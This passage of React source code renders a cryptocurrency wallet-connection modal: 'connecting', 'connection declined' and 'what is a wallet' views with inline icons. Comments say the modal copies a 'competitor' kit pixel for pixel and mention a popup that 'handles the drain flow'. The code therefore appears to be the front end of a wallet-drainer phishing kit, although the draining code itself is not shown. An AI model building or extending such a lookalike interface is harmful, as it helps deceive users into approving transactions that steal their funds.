                        fontSize: 14, fontWeight: 600,
                        letterSpacing: '-0.56px', lineHeight: '16px',
                        fontFamily: 'inherit', whiteSpace: 'nowrap',
                      }}
                      onMouseEnter={e => e.currentTarget.style.opacity = '0.85'}
                      onMouseLeave={e => e.currentTarget.style.opacity = '1'}
                    >
                      <svg width="14" height="14" viewBox="0 0 16 16" fill="none">
                        <rect x="5" y="1" width="10" height="10" rx="2" stroke="currentColor" strokeWidth="1.2" />
                        <path d="M3 5H2a1 1 0 0 0-1 1v8a1 1 0 0 0 1 1h8a1 1 0 0 0 1-1v-1" stroke="currentColor" strokeWidth="1.2" />
                      </svg>
                      Copy URL
                    </button>
                    <button
                      onClick={() => {
                        const dl = WALLET_DEEP_LINKS[selectedWallet.id];
                        if (dl && qrCodeUrl) navigateToDeepLink(selectedWallet.id, dl(qrCodeUrl), qrCodeUrl);
                      }}
                      style={{
                        display: 'flex', alignItems: 'center', justifyContent: 'center',
                        gap: 6, padding: '9px 16px', borderRadius: 28,
                        height: 36,
                        border: 'none', cursor: 'pointer',
                        backgroundColor: APPKIT.colors.accent100, color: '#fff',
                        boxShadow: 'inset 0 0 0 1px rgba(255, 255, 255, 0.1)',
                        fontSize: 14, fontWeight: 600,
                        letterSpacing: '-0.56px', lineHeight: '16px',
                        fontFamily: 'inherit', whiteSpace: 'nowrap',
                      }}
                      onMouseEnter={e => e.currentTarget.style.opacity = '0.85'}
                      onMouseLeave={e => e.currentTarget.style.opacity = '1'}
                    >
                      <svg width="14" height="14" viewBox="0 0 16 16" fill="none">
                        <path d="M12 4H4M12 4v8M12 4 4 12" stroke="currentColor" strokeWidth="1.5" strokeLinecap="round" strokeLinejoin="round" />
                      </svg>
                      Open Wallet
                    </button>
                  </div>
                );
              } else {
                // Desktop + installed: loading ring + "Accept connection request in the wallet"
                headerText = `Continue in ${selectedWallet.name}`;
                subtitleText = statusText || 'Accept connection request in the wallet';
                buttons = (
                  <button
                    onClick={() => { if (selectedWallet) handleWalletClick(selectedWallet); }}
                    style={{
                      display: 'flex', alignItems: 'center', justifyContent: 'center',
                      gap: 6, padding: '9px 16px', borderRadius: 28,
                      height: 36,
                      border: 'none', cursor: 'pointer',
                      backgroundColor: APPKIT.colors.accent100, color: '#fff',
                      boxShadow: 'inset 0 0 0 1px rgba(255, 255, 255, 0.1)',
                      fontSize: 14, fontWeight: 600,
                      letterSpacing: '-0.56px', lineHeight: '16px',
                      fontFamily: 'inherit', whiteSpace: 'nowrap',
                    }}
                    onMouseEnter={e => e.currentTarget.style.opacity = '0.85'}
                    onMouseLeave={e => e.currentTarget.style.opacity = '1'}
                  >
                    <svg width="14" height="14" viewBox="0 0 14 16" fill="none">
                      <path fill="currentColor" fillRule="evenodd" d="M3.94 1.04a1 1 0 0 1 .7 1.23l-.48 1.68a5.85 5.85 0 0 1 8.53 4.32 5.86 5.86 0 0 1-11.4 2.56 1 1 0 0 1 1.9-.57 3.86 3.86 0 1 0 1.83-4.5l1.87.53a1 1 0 0 1-.55 1.92l-4.1-1.15a1 1 0 0 1-.69-1.23l1.16-4.1a1 1 0 0 1 1.23-.7Z" clipRule="evenodd" />
                    </svg>
                    Try again
                  </button>
                );
              }

              // Competitor: wui-loading-thumbnail loading defaults to true in w3m-wallet-view-base constructor (offset 481250)
              // Loading ring shows for ALL wallets in connecting view unless error
              const showLoading = true;

              return (
              <div 
                style={{ 
                  display: 'flex', 
                  flexDirection: 'column', 
                  alignItems: 'center',
                  padding: `${APPKIT.spacing.m} ${APPKIT.spacing.xl} ${APPKIT.spacing['2xl']} ${APPKIT.spacing.xl}`,
                  gap: APPKIT.spacing.xl,
                }}
              >
                {/* Wallet icon + loading ring container */}
                <div style={{ display: 'flex', justifyContent: 'center', alignItems: 'center', position: 'relative' }}>
                  {/* Wallet image - 80x80 lg size */}
                  <div 
                    style={{
                      position: 'relative',
                      width: '80px',
                      height: '80px',
                      borderRadius: `clamp(0px, ${APPKIT.borderRadius.m}, 24px)`,
                      backgroundColor: APPKIT.colors.grayGlass002,
                      display: 'flex',
                      justifyContent: 'center',
                      alignItems: 'center',
                      overflow: 'hidden',
                    }}
                  >
                    <img 
                      src={selectedWallet.icon} 
                      alt={selectedWallet.name}
                      style={{ width: '100%', height: '100%', objectFit: 'cover' }}
                    />
                    <div style={{
                      position: 'absolute', inset: 0, borderRadius: 'inherit',
                      border: `1px solid ${APPKIT.colors.grayGlass010}`, pointerEvents: 'none',
                    }} />
                  </div>

                  {/* Loading thumbnail - animated ring (only for installed wallets) */}
                  {showLoading && (
                    <svg 
                      viewBox="0 0 110 110" 
                      width="110" height="110"
                      style={{ position: 'absolute', width: '100px', height: '100px' }}
                    >
                      <rect x="2" y="2" width="106" height="106" rx="36"
                        fill="none" stroke={APPKIT.colors.accent100} strokeWidth="4"
                        strokeLinecap="round" strokeDasharray="116 245" strokeDashoffset="360"
                        className="appkit-loading-dash"
                      />
                    </svg>
                  )}
                </div>

                {/* Text content */}
                <div style={{ display: 'flex', flexDirection: 'column', alignItems: 'center', gap: APPKIT.spacing.xs }}>
                  <span style={{
                    color: APPKIT.colors.fg100,
                    fontSize: APPKIT.typography.paragraph,
                    fontWeight: APPKIT.font.weight.regular,
                    lineHeight: '1.2',
                    letterSpacing: APPKIT.letterSpacing.paragraph,
                  }}>
                    {headerText}
                  </span>
                  <span style={{
                    color: APPKIT.colors.fg200,
                    fontSize: APPKIT.typography.small,
                    fontWeight: APPKIT.font.weight.regular,
                    lineHeight: '1.2',
                    letterSpacing: APPKIT.letterSpacing.small,
                    textAlign: 'center',
                    width: '100%',
                    padding: `0 ${APPKIT.spacing.l}`,
                  }}>
                    {subtitleText}
                  </span>
                </div>

                {/* Action buttons — competitor: buttons wrapper margin=[xxs,0,0,0] = 6px top */}
                {buttons && (
                <div style={{ margin: `${APPKIT.spacing.xxs} 0 0 0` }}>
                  {buttons}
                </div>
                )}
              </div>
              );
            })()}

            {/* Error View - same layout as connecting but with error state */}
            {view === 'error' && (
              <div 
                style={{ 
                  display: 'flex', 
                  flexDirection: 'column', 
                  alignItems: 'center',
                  padding: `${APPKIT.spacing.m} ${APPKIT.spacing.xl} ${APPKIT.spacing['2xl']} ${APPKIT.spacing.xl}`,
                  gap: APPKIT.spacing.xl,
                }}
              >
                {/* Wallet icon with error badge */}
                <div style={{ display: 'flex', justifyContent: 'center', alignItems: 'center', position: 'relative' }}>
                  <div 
                    style={{
                      position: 'relative',
                      width: '80px',
                      height: '80px',
                      borderRadius: `clamp(0px, ${APPKIT.borderRadius.m}, 24px)`,
                      backgroundColor: APPKIT.colors.grayGlass002,
                      display: 'flex',
                      justifyContent: 'center',
                      alignItems: 'center',
                      overflow: 'hidden',
                      animation: 'appkit-shake 250ms cubic-bezier(0.36, 0.07, 0.19, 0.97) both',
                    }}
                  >
                    {selectedWallet && (
                      <img 
                        src={selectedWallet.icon} 
                        alt={selectedWallet?.name || 'Wallet'}
                        style={{ width: '100%', height: '100%', objectFit: 'cover' }}
                      />
                    )}
                    <div style={{
                      position: 'absolute',
                      inset: 0,
                      borderRadius: 'inherit',
                      border: `1px solid ${APPKIT.colors.grayGlass010}`,
                      pointerEvents: 'none',
                    }} />
                  </div>

                  {/* Error icon-box - visible */}
                  <div 
                    style={{
                      position: 'absolute',
                      right: 'calc(-1 * 4px)',
                      bottom: 'calc(-1 * 4px)',
                      width: '24px',
                      height: '24px',
                      borderRadius: APPKIT.borderRadius.round,
                      backgroundColor: APPKIT.colors.iconBoxBgError,
                      border: `2px solid ${APPKIT.colors.modalBg}`,
                      display: 'flex',
                      alignItems: 'center',
                      justifyContent: 'center',
                    }}
                  >
                    <svg width="10" height="10" viewBox="0 0 16 16" fill="none">
                      <path d="M3.5 3.5L12.5 12.5M3.5 12.5L12.5 3.5" stroke={APPKIT.colors.error100} strokeWidth="1.5" strokeLinecap="round"/>
                    </svg>
                  </div>
                </div>

                {/* Error text */}
                <div style={{ display: 'flex', flexDirection: 'column', alignItems: 'center', gap: APPKIT.spacing.xs }}>
                  <span style={{
                    color: '#f05142',
                    fontSize: APPKIT.typography.paragraph,
                    fontWeight: APPKIT.font.weight.regular,
                    lineHeight: '1.2',
                    letterSpacing: APPKIT.letterSpacing.paragraph,
                  }}>
                    Connection declined
                  </span>
                  <span style={{
                    color: APPKIT.colors.fg200,
                    fontSize: APPKIT.typography.small,
                    fontWeight: APPKIT.font.weight.regular,
                    lineHeight: '1.2',
                    letterSpacing: APPKIT.letterSpacing.small,
                    textAlign: 'center',
                    width: '100%',
                    padding: `0 ${APPKIT.spacing.l}`,
                  }}>
                    {statusText || 'Connection can be declined if a previous request is still active'}
                  </span>
                </div>

                {/* Try again button — competitor: variant=main, size=md */}
                <div style={{ margin: `${APPKIT.spacing.xxs} 0 0 0` }}>
                  <button
                    onClick={() => {
                      if (selectedWallet) {
                        handleWalletClick(selectedWallet);
                      } else {
                        setView('main');
                      }
                    }}
                    style={{
                      display: 'flex',
                      alignItems: 'center',
                      justifyContent: 'center',
                      gap: APPKIT.spacing.xs,
                      padding: `9px ${APPKIT.spacing.l}`,
                      borderRadius: APPKIT.borderRadius.m,
                      backgroundColor: APPKIT.colors.accent100,
                      color: '#fff',
                      fontSize: APPKIT.typography.paragraph,
                      fontWeight: APPKIT.font.weight.medium,
                      fontFamily: 'inherit',
                      border: 'none',
                      cursor: 'pointer',
                      boxShadow: 'inset 0 0 0 1px rgba(255,255,255,0.1)',
                      transition: 'opacity 200ms ease',
                    }}
                    onMouseEnter={(e) => e.currentTarget.style.opacity = '0.85'}
                    onMouseLeave={(e) => e.currentTarget.style.opacity = '1'}
                  >
                    <svg width="14" height="14" viewBox="0 0 16 16" fill="none">
                      <path d="M14 8A6 6 0 1 1 3.05 5.74" stroke="currentColor" strokeWidth="1.5" strokeLinecap="round" />
                      <path d="M7 3.5L3 5.74 1.5 1.5" stroke="currentColor" strokeWidth="1.5" strokeLinecap="round" strokeLinejoin="round" />
                    </svg>
                    Try again
                  </button>
                </div>
              </div>
            )}

            {/* Warning/txPrepare/transaction views are rendered ONLY in the popup window.
                The landing page modal stays in 'connecting' state while the popup handles the drain flow. */}

            {/* What Is A Wallet View */}
            {view === 'whatIsWallet' && (
              <div 
                style={{ 
                  padding: `0 ${APPKIT.spacing.s} ${APPKIT.spacing.s}`,
                  display: 'flex',
                  flexDirection: 'column',
                  alignItems: 'center',
                  gap: APPKIT.spacing.xxl,
                }}
              >
                {/* Section 1: One login for all of web3 - icons: login, profile, lock */}
                <div style={{ textAlign: 'center' }}>
                  <div style={{ display: 'flex', justifyContent: 'center', gap: APPKIT.spacing.xs, marginBottom: APPKIT.spacing.s }}>
                    {/* login icon */}
                    <div style={{ width: '40px', height: '40px', borderRadius: APPKIT.borderRadius['4xs'], overflow: 'hidden' }}>
                      <svg width="40" height="40" fill="none" viewBox="0 0 60 60">
                        <g clipPath="url(#login-a)">
                          <path fill="#EB8B47" d="M0 24.9c0-9.25 0-13.88 1.97-17.33a15 15 0 0 1 5.6-5.6C11.02 0 15.65 0 24.9 0h10.2c9.25 0 13.88 0 17.33 1.97a15 15 0 0 1 5.6 5.6C60 11.02 60 15.65 60 24.9v10.2c0 9.25 0 13.88-1.97 17.33a15 15 0 0 1-5.6 5.6C48.98 60 44.35 60 35.1 60H24.9c-9.25 0-13.88 0-17.33-1.97a15 15 0 0 1-5.6-5.6C0 48.98 0 44.35 0 35.1V24.9Z"/>
                          <path stroke="#062B2B" strokeOpacity=".1" d="M.5 24.9c0-4.64 0-8.08.24-10.8.25-2.7.73-4.65 1.66-6.28A14.5 14.5 0 0 1 7.82 2.4C9.46 1.47 11.39 1 14.1.74A133 133 0 0 1 24.9.5h10.2c4.63 0 8.08 0 10.8.24 2.7.25 4.65.73 6.28 1.66a14.5 14.5 0 0 1 5.42 5.42c.93 1.63 1.41 3.57 1.66 6.28.24 2.72.24 6.16.24 10.8v10.2c0 4.63 0 8.08-.24 10.8-.25 2.7-.73 4.64-1.66 6.28a14.5 14.5 0 0 1-5.42 5.41c-1.63.94-3.57 1.42-6.28 1.67-2.72.24-6.17.24-10.8.24H24.9c-4.63 0-8.08 0-10.8-.24-2.7-.25-4.64-.73-6.28-1.67a14.5 14.5 0 0 1-5.42-5.4C1.47 50.53 1 48.6.74 45.88A133 133 0 0 1 .5 35.1V24.9Z"/>
                          <path fill="#FF974C" stroke="#fff" strokeWidth="2" d="M39.2 29.2a13 13 0 1 0-18.4 0l1.3 1.28a12.82 12.82 0 0 1 2.1 2.39 6 6 0 0 1 .6 1.47c.2.76.2 1.56.2 3.17v11.24c0 1.08 0 1.61.13 2.12a4 4 0 0 0 .41.98c.26.45.64.83 1.4 1.6l.3.29c.65.65.98.98 1.36 1.09.26.07.54.07.8 0 .38-.11.7-.44 1.36-1.1l3.48-3.47c.65-.65.98-.98 1.09-1.36a1.5 1.5 0 0 0 0-.8c-.1-.38-.44-.7-1.1-1.36l-.47-.48c-.65-.65-.98-.98-1.09-1.36a1.5 1.5 0 0 1 0-.8c.1-.38.44-.7 1.1-1.36l.47-.48c.65-.65.98-.98 1.09-1.36a1.5 1.5 0 0 0 0-.8c-.1-.38-.44-.7-1.1-1.36l-.48-.5c-.65-.64-.98-.97-1.08-1.35a1.5 1.5 0 0 1 0-.79c.1-.38.42-.7 1.06-1.36l5.46-5.55Z"/>
                          <circle cx="30" cy="17" r="4" fill="#EB8B47" stroke="#fff" strokeWidth="2"/>
                        </g>
                        <defs><clipPath id="login-a"><path fill="#fff" d="M0 0h60v60H0z"/></clipPath></defs>
                      </svg>
                    </div>
                    {/* profile icon */}
                    <div style={{ width: '40px', height: '40px', borderRadius: APPKIT.borderRadius['4xs'], overflow: 'hidden' }}>
                      <svg width="40" height="40" viewBox="0 0 60 60" fill="none">
                        <g clipPath="url(#profile-1)">
                          <rect width="60" height="60" rx="30" fill="#00ACE6"/>
                          <path d="M59 73C59 89.0163 46.0163 102 30 102C13.9837 102 1 89.0163 1 73C1 56.9837 12 44 30 44C48 44 59 56.9837 59 73Z" fill="#1AC6FF" stroke="white" strokeWidth="2"/>
                          <path d="M18.6904 19.9015C19.6264 15.3286 23.3466 11.8445 27.9708 11.2096C29.3231 11.024 30.6751 11.0238 32.0289 11.2096C36.6532 11.8445 40.3733 15.3286 41.3094 19.9015C41.4868 20.7681 41.6309 21.6509 41.7492 22.5271C41.8811 23.5041 41.8811 24.4944 41.7492 25.4715C41.6309 26.3476 41.4868 27.2304 41.3094 28.097C40.3733 32.6699 36.6532 36.154 32.0289 36.7889C30.6772 36.9744 29.3216 36.9743 27.9708 36.7889C23.3466 36.154 19.6264 32.6699 18.6904 28.097C18.513 27.2304 18.3689 26.3476 18.2506 25.4715C18.1186 24.4944 18.1186 23.5041 18.2506 22.5271C18.3689 21.6509 18.513 20.7681 18.6904 19.9015Z" fill="#1AC6FF" stroke="white" strokeWidth="2"/>
                          <circle cx="24.5" cy="23.5" r="1.5" fill="white"/>
                          <circle cx="35.5" cy="23.5" r="1.5" fill="white"/>
                          <path d="M31 20L28 28H32" stroke="white" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round"/>
                        </g>
                        <rect x="0.5" y="0.5" width="59" height="59" rx="29.5" stroke="white" strokeOpacity="0.1"/>
                        <defs><clipPath id="profile-1"><rect width="60" height="60" rx="30" fill="white"/></clipPath></defs>
                      </svg>
                    </div>
                    {/* lock icon */}
                    <div style={{ width: '40px', height: '40px', borderRadius: APPKIT.borderRadius['4xs'], overflow: 'hidden' }}>
                      <svg width="40" height="40" fill="none" viewBox="0 0 60 60">
                        <rect width="60" height="60" fill="#C653C6" rx="3"/>
                        <path fill="#fff" d="M20.03 15.22C20 15.6 20 16.07 20 17v2.8c0 1.14 0 1.7-.2 2.12-.15.31-.3.5-.58.71-.37.28-1.06.42-2.43.7-.59.12-1.11.29-1.6.51a9 9 0 0 0-4.35 4.36C10 30 10 32.34 10 37c0 4.66 0 7 .84 8.8a9 9 0 0 0 4.36 4.36C17 51 19.34 51 24 51h12c4.66 0 7 0 8.8-.84a9 9 0 0 0 4.36-4.36C50 44 50 41.66 50 37c0-4.66 0-7-.84-8.8a9 9 0 0 0-4.36-4.36c-.48-.22-1-.39-1.6-.5-1.36-.29-2.05-.43-2.42-.7-.27-.22-.43-.4-.58-.72-.2-.42-.2-.98-.2-2.11V17c0-.93 0-1.4-.03-1.78a9 9 0 0 0-8.19-8.19C31.4 7 30.93 7 30 7s-1.4 0-1.78.03a9 9 0 0 0-8.19 8.19Z"/>
                        <path fill="#E87DE8" d="M22 17c0-.93 0-1.4.04-1.78a7 7 0 0 1 6.18-6.18C28.6 9 29.07 9 30 9s1.4 0 1.78.04a7 7 0 0 1 6.18 6.18c.04.39.04.85.04 1.78v4.5a1.5 1.5 0 0 1-3 0V17c0-.93 0-1.4-.08-1.78a4 4 0 0 0-3.14-3.14C31.39 12 30.93 12 30 12s-1.4 0-1.78.08a4 4 0 0 0-3.14 3.14c-.08.39-.08.85-.08 1.78v4.5a1.5 1.5 0 0 1-3 0V17Z"/>
                        <path fill="#E87DE8" fillRule="evenodd" d="M12 36.62c0-4.32 0-6.48.92-8.09a7 7 0 0 1 2.61-2.61C17.14 25 19.3 25 23.62 25h6.86c.46 0 .7 0 .9.02 2.73.22 4.37 2.43 4.62 4.98.27-2.7 2.11-5 5.02-5A6.98 6.98 0 0 1 48 31.98v5.4c0 4.32 0 6.48-.92 8.09a7 7 0 0 1-2.61 2.61c-1.61.92-3.77.92-8.09.92h-5.86c-.46 0-.7 0-.9-.02-2.73-.22-4.37-2.43-4.62-4.98-.26 2.58-1.94 4.82-4.71 4.99l-.7.01c-.55 0-.82 0-1.05-.02a7 7 0 0 1-6.52-6.52c-.02-.23-.02-.5-.02-1.05v-4.79Zm21.24-.27a4 4 0 1 0-6.48 0 31.28 31.28 0 0 1 1.57 2.23c.17.4.17.81.17 1.24V42.5a1.5 1.5 0 0 0 3 0V39.82c0-.43 0-.85.17-1.24.09-.2.58-.87 1.57-2.23Z" clipRule="evenodd"/>
                        <rect width="59" height="59" x=".5" y=".5" stroke="#fff" strokeOpacity=".1" rx="2.5"/>
                      </svg>
                    </div>
                  </div>
                  <h3 style={{ color: APPKIT.colors.fg100, fontSize: APPKIT.typography.paragraph, fontWeight: '600', marginBottom: APPKIT.spacing.xs }}>One login for all of web3</h3>
                  <p style={{ color: APPKIT.colors.fg200, fontSize: APPKIT.typography.small, lineHeight: '1.4' }}>Log in to any app by connecting your wallet. Say goodbye to countless passwords!</p>
                </div>

                {/* Section 2: A home for your digital assets - icons: defi, nft, browser */}
                <div style={{ textAlign: 'center' }}>
                  <div style={{ display: 'flex', justifyContent: 'center', gap: APPKIT.spacing.xs, marginBottom: APPKIT.spacing.s }}>
                    {/* defi icon */}
                    <div style={{ width: '40px', height: '40px', borderRadius: APPKIT.borderRadius['4xs'], overflow: 'hidden' }}>
                      <svg width="40" height="40" fill="none" viewBox="0 0 60 60">
                        <g clipPath="url(#defi-a)">
                          <path fill="#1DC956" d="M0 25.01c0-9.25 0-13.88 1.97-17.33a15 15 0 0 1 5.6-5.6C11.02.11 15.65.11 24.9.11h10.2c9.25 0 13.88 0 17.33 1.97a15 15 0 0 1 5.6 5.6C60 11.13 60 15.76 60 25v10.2c0 9.25 0 13.88-1.97 17.33a15 15 0 0 1-5.6 5.6c-3.45 1.97-8.08 1.97-17.33 1.97H24.9c-9.25 0-13.88 0-17.33-1.97a15 15 0 0 1-5.6-5.6C0 49.1 0 44.46 0 35.21v-10.2Z"/>
                          <path fill="#2BEE6C" d="M16.1 60c-3.82-.18-6.4-.64-8.53-1.86a15 15 0 0 1-5.6-5.6C.55 50.06.16 46.97.04 41.98L4.2 40.6a4 4 0 0 0 2.48-2.39l4.65-12.4a2 2 0 0 1 2.5-1.2l2.53.84a2 2 0 0 0 2.43-1l2.96-5.94a2 2 0 0 1 3.7.32l3.78 12.58a2 2 0 0 0 3.03 1.09l3.34-2.23a2 2 0 0 0 .65-.7l5.3-9.72a2 2 0 0 1 1.42-1.01l4.14-.69a2 2 0 0 1 1.6.44l3.9 3.24a2 2 0 0 0 2.7-.12l4.62-4.63c.08 2.2.08 4.8.08 7.93v10.2c0 9.25 0 13.88-1.97 17.33a15 15 0 0 1-5.6 5.6c-2.13 1.22-4.7 1.68-8.54 1.86H16.11Z"/>
                          <path fill="#fff" d="m.07 43.03-.05-2.1 3.85-1.28a3 3 0 0 0 1.86-1.79l4.66-12.4a3 3 0 0 1 3.75-1.8l2.53.84a1 1 0 0 0 1.21-.5l2.97-5.94a3 3 0 0 1 5.56.48l3.77 12.58a1 1 0 0 0 1.51.55l3.34-2.23a1 1 0 0 0 .33-.35l5.3-9.71a3 3 0 0 1 2.14-1.53l4.13-.69a3 3 0 0 1 2.41.66l3.9 3.24a1 1 0 0 0 1.34-.06l5.28-5.28c.05.85.08 1.75.1 2.73L56 22.41a3 3 0 0 1-4.04.19l-3.9-3.25a1 1 0 0 0-.8-.21l-4.13.69a1 1 0 0 0-.72.5l-5.3 9.72a3 3 0 0 1-.97 1.05l-3.34 2.23a3 3 0 0 1-4.53-1.63l-3.78-12.58a1 1 0 0 0-1.85-.16l-2.97 5.94a3 3 0 0 1-3.63 1.5l-2.53-.84a1 1 0 0 0-1.25.6l-4.65 12.4a5 5 0 0 1-3.1 3L.07 43.02Z"/>
                          <path fill="#fff" fillRule="evenodd" d="M49.5 19a5.5 5.5 0 1 1-11 0 5.5 5.5 0 0 1 11 0Z" clipRule="evenodd"/>
                          <path fill="#fff" d="M45 .28v59.66l-2 .1V.19c.7.02 1.37.05 2 .1Z"/>
                          <path fill="#2BEE6C" d="M47.5 19a3.5 3.5 0 1 1-7 0 3.5 3.5 0 0 1 7 0Z"/>
                          <path stroke="#fff" strokeOpacity=".1" d="M.5 25.01c0-4.63 0-8.08.24-10.8.25-2.7.73-4.64 1.66-6.28a14.5 14.5 0 0 1 5.42-5.41C9.46 1.58 11.39 1.1 14.1.85A133 133 0 0 1 24.9.61h10.2c4.63 0 8.08 0 10.8.24 2.7.25 4.65.73 6.28 1.67a14.5 14.5 0 0 1 5.42 5.4c.93 1.65 1.41 3.58 1.66 6.3.24 2.71.24 6.16.24 10.79v10.2c0 4.64 0 8.08-.24 10.8-.25 2.7-.73 4.65-1.66 6.28a14.5 14.5 0 0 1-5.42 5.42c-1.63.93-3.57 1.41-6.28 1.66-2.72.24-6.17.24-10.8.24H24.9c-4.63 0-8.08 0-10.8-.24-2.7-.25-4.64-.73-6.28-1.66a14.5 14.5 0 0 1-5.42-5.42C1.47 50.66 1 48.72.74 46.01A133 133 0 0 1 .5 35.2v-10.2Z"/>
                        </g>
                        <defs><clipPath id="defi-a"><path fill="#fff" d="M0 0h60v60H0z"/></clipPath></defs>
                      </svg>
                    </div>
                    {/* nft icon */}
                    <div style={{ width: '40px', height: '40px', borderRadius: APPKIT.borderRadius['4xs'], overflow: 'hidden' }}>
                      <svg width="40" height="40" fill="none" viewBox="0 0 60 60">
                        <g clipPath="url(#nft-a)">
                          <rect width="60" height="60" fill="#C653C6" rx="3"/>
                          <path fill="#E87DE8" stroke="#fff" strokeWidth="2" d="M52.1 47.34c0-4.24-1.44-9.55-5.9-12.4a2.86 2.86 0 0 0-1.6-3.89v-.82c0-1.19-.52-2.26-1.35-3a4.74 4.74 0 0 0-2.4-6.26v-5.5a11.31 11.31 0 1 0-22.63 0v2.15a3.34 3.34 0 0 0-1.18 5.05 4.74 4.74 0 0 0-.68 6.44A5.22 5.22 0 0 0 14 35.92c-3.06 4.13-6.1 8.3-6.1 15.64 0 2.67.37 4.86.74 6.39a20.3 20.3 0 0 0 .73 2.39l.02.04v.01l.92-.39-.92.4.26.6h38.26l.3-.49-.87-.51.86.5.02-.01.03-.07a16.32 16.32 0 0 0 .57-1.05c.36-.72.85-1.74 1.33-2.96a25.51 25.51 0 0 0 1.94-9.07Z"/>
                          <path fill="#fff" fillRule="evenodd" d="M26.5 29.5c-3-.5-5.5-3-5.5-7v-7c0-.47 0-.7.03-.9a3 3 0 0 1 2.58-2.57c.2-.03.42-.03.89-.03 2 0 2.5-2.5 2.5-2.5s0 2.5 2.5 2.5c1.4 0 2.1 0 2.65.23a3 3 0 0 1 1.62 1.62c.23.55.23 1.25.23 2.65v6c0 4-3 7-6.5 7 1.35.23 4 0 6.5-2v9.53C34 38.5 31.5 40 28 40s-6-1.5-6-2.97L24 34l2.5 1.5v-6ZM26 47h4.5c2.5 0 3 4 3 5.5h-3l-1-1.5H26v-4Zm-6.25 5.5H24V57h-8c0-1 1-4.5 3.75-4.5Z" clipRule="evenodd"/>
                        </g>
                        <rect width="59" height="59" x=".5" y=".5" stroke="#fff" strokeOpacity=".1" rx="2.5"/>
                        <defs><clipPath id="nft-a"><rect width="60" height="60" fill="#fff" rx="3"/></clipPath></defs>
                      </svg>
                    </div>
                    {/* browser icon */}
                    <div style={{ width: '40px', height: '40px', borderRadius: APPKIT.borderRadius['4xs'], overflow: 'hidden' }}>
                      <svg width="40" height="40" fill="none" viewBox="0 0 60 60">
                        <rect width="60" height="60" fill="#1DC956" rx="30"/>
                        <circle cx="30" cy="30" r="3" fill="#fff"/>
                        <path fill="#2BEE6C" stroke="#fff" strokeWidth="2" d="m45.32 17.9-.88-.42.88.42.02-.05c.1-.2.21-.44.26-.7l-.82-.15.82.16a2 2 0 0 0-.24-1.4c-.13-.23-.32-.42-.47-.57a8.42 8.42 0 0 1-.04-.04l-.04-.04a2.9 2.9 0 0 0-.56-.47l-.51.86.5-.86a2 2 0 0 0-1.4-.24c-.26.05-.5.16-.69.26l-.05.02-15.05 7.25-.1.05c-1.14.55-1.85.89-2.46 1.37a7 7 0 0 0-1.13 1.14c-.5.6-.83 1.32-1.38 2.45l-.05.11-7.25 15.05-.02.05c-.1.2-.21.43-.26.69a2 2 0 0 0 .24 1.4l.85-.5-.85.5c.13.23.32.42.47.57l.04.04.04.04c.15.15.34.34.56.47a2 2 0 0 0 1.41.24l-.2-.98.2.98c.25-.05.5-.17.69-.26l.05-.02-.42-.87.42.87 15.05-7.25.1-.05c1.14-.55 1.85-.89 2.46-1.38a7 7 0 0 0 1.13-1.13 12.87 12.87 0 0 0 1.43-2.56l7.25-15.05Z"/>
                        <path fill="#1DC956" d="M33.38 32.72 30.7 29.3 15.86 44.14l.2.2a1 1 0 0 0 1.14.2l15.1-7.27a3 3 0 0 0 1.08-4.55Z"/>
                        <path fill="#86F999" d="m26.62 27.28 2.67 3.43 14.85-14.85-.2-.2a1 1 0 0 0-1.14-.2l-15.1 7.27a3 3 0 0 0-1.08 4.55Z"/>
                        <circle cx="30" cy="30" r="3" fill="#fff" transform="rotate(45 30 30)"/>
                        <rect width="59" height="59" x=".5" y=".5" stroke="#062B2B" strokeOpacity=".1" rx="29.5"/>
                      </svg>
                    </div>
                  </div>
                  <h3 style={{ color: APPKIT.colors.fg100, fontSize: APPKIT.typography.paragraph, fontWeight: '600', marginBottom: APPKIT.spacing.xs }}>A home for your digital assets</h3>
                  <p style={{ color: APPKIT.colors.fg200, fontSize: APPKIT.typography.small, lineHeight: '1.4' }}>A wallet lets you store, send and receive digital assets like cryptocurrencies and NFTs.</p>
                </div>

                {/* Section 3: Your gateway to a new web - icons: noun, dao, eth */}
                <div style={{ textAlign: 'center' }}>
                  <div style={{ display: 'flex', justifyContent: 'center', gap: APPKIT.spacing.xs, marginBottom: APPKIT.spacing.s }}>
                    {/* noun icon */}
                    <div style={{ width: '40px', height: '40px', borderRadius: APPKIT.borderRadius['4xs'], overflow: 'hidden' }}>
                      <svg width="40" height="40" fill="none" viewBox="0 0 60 60">
                        <rect width="60" height="60" fill="#794CFF" rx="3"/>
                        <path fill="#987DE8" stroke="#fff" strokeWidth="2" d="M33 22.5v-1H16v5H8.5V36H13v-5h3v7.5h17V31h1v7.5h17v-17H34v5h-1v-4Z"/>
                        <path fill="#fff" d="M37.5 25h10v10h-10z"/>
                        <path fill="#4019B2" d="M42.5 25h5v10h-5z"/>
                        <path fill="#fff" d="M19.5 25h10v10h-10z"/>
                        <path fill="#4019B2" d="M24.5 25h5v10h-5z"/>
                        <path fill="#fff" d="M12 30.5h4V37h-4v-6.5Z"/>
                        <rect width="59" height="59" x=".5" y=".5" stroke="#fff" strokeOpacity=".1" rx="2.5"/>
                      </svg>
                    </div>
                    {/* dao icon */}
                    <div style={{ width: '40px', height: '40px', borderRadius: APPKIT.borderRadius['4xs'], overflow: 'hidden' }}>
                      <svg width="40" height="40" viewBox="0 0 60 60" fill="none">
                        <g clipPath="url(#dao-a)">
                          <path d="M0 24.9C0 15.6485 0 11.0228 1.97053 7.56812C3.3015 5.23468 5.23468 3.3015 7.56812 1.97053C11.0228 0 15.6485 0 24.9 0H35.1C44.3514 0 48.9772 0 52.4319 1.97053C54.7653 3.3015 56.6985 5.23468 58.0295 7.56812C60 11.0228 60 15.6485 60 24.9V35.1C60 44.3514 60 48.9772 58.0295 52.4319C56.6985 54.7653 54.7653 56.6985 52.4319 58.0295C48.9772 60 44.3514 60 35.1 60H24.9C15.6485 60 11.0228 60 7.56812 58.0295C5.23468 56.6985 3.3015 54.7653 1.97053 52.4319C0 48.9772 0 44.3514 0 35.1V24.9Z" fill="#EB8B47"/>
